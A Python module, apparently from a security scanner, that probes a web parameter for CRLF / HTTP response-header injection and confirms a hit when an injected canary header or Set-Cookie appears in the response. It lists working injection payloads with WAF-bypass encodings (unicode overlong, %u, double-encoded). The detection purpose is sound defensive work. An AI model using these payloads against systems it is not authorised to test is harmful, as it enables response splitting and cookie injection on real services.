"""Technique-aware CRLF / HTTP-response-header injection detection.

Confirms that an injected CR/LF sequence split the response so our header lands
in the RESPONSE headers — never on a body reflection or a mere 500:

    header-injection -- an injected ``X-<marker>`` header appears in the response.
    cookie-injection -- an injected ``Set-Cookie: <marker>=injected`` appears.

The marker is unique and attacker-chosen, so a header carrying it cannot arise
naturally — confirmation needs no baseline. CR/LF is delivered percent-encoded
(``%0d%0a``), raw (``\\r\\n`` -> quoted to %0D%0A by the transport), LF-only, and
via the unicode (``%E5%98%8A%E5%98%8D``) / ``%u000d%u000a`` WAF-bypass forms.
Operates over a ``send(value) -> response`` boundary (the engine needs response
headers); pure helpers are offline testable.
"""

from __future__ import annotations

from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

MARKER = "crlfcanary"
_INJECTED_HEADER = f"x-{MARKER}"
_INJECTED_COOKIE = f"{MARKER}=injected"


class CRLFTechnique(str, Enum):
    HEADER = "header-injection"
    COOKIE = "cookie-injection"


@dataclass(frozen=True)
class CRLFFinding:
    technique: CRLFTechnique
    payload: str
    confidence: int
    evidence: str


def crlf_payloads(original_value: str = "") -> List[str]:
    """CR/LF-injection payloads delivering a marked header/cookie, with the
    common encoding and WAF-bypass variants."""
    ov = original_value
    seqs = [
        "%0d%0a",                     # CRLF percent-encoded
        "\r\n",                       # raw (transport quotes to %0D%0A)
        "%0a",                        # LF only
        "%E5%98%8A%E5%98%8D",         # unicode CR/LF (U+560A/U+560D) overlong bypass
        "%u000d%u000a",               # IIS %u bypass
        "%250d%250a",                 # double-encoded (double-decoding servers)
    ]
    payloads: List[str] = []
    for s in seqs:
        payloads.append(f"{ov}{s}Set-Cookie:{_INJECTED_COOKIE}")
        payloads.append(f"{ov}{s}X-{MARKER}:injected")
    return payloads


def confirm_crlf(headers) -> Tuple[Optional[CRLFTechnique], str]:
    """An injected marker appears in the RESPONSE headers (name or Set-Cookie
    value). A sanitised/encoded CR/LF never reaches the headers, so this is
    execution-proof and needs no baseline."""
    if not headers:
        return None, ""
    try:
        items = list(headers.items())
    except AttributeError:
        return None, ""
    for name, value in items:
        lname = (name or "").lower()
        lval = (value or "").lower()
        if lname == _INJECTED_HEADER or lname.startswith(_INJECTED_HEADER):
            return CRLFTechnique.HEADER, f"injected response header present: {name}"
        if lname == "set-cookie" and _INJECTED_COOKIE in lval:
            return CRLFTechnique.COOKIE, f"injected Set-Cookie present: {value[:80]}"
    return None, ""


def probe_and_confirm_crlf(
    send: Callable[[str], object],
    *,
    original_value: str = "",
) -> Optional[CRLFFinding]:
    """Run the CRLF process against a ``send(value) -> response`` boundary.

    ``response`` must expose ``.headers`` (mapping). Returns the FIRST confirmed
    :class:`CRLFFinding`, else None.
    """
    for payload in crlf_payloads(original_value):
        resp = send(payload)
        if resp is None:
            continue
        technique, evidence = confirm_crlf(getattr(resp, "headers", {}) or {})
        if technique:
            return CRLFFinding(technique, payload, 90, evidence)
    return None
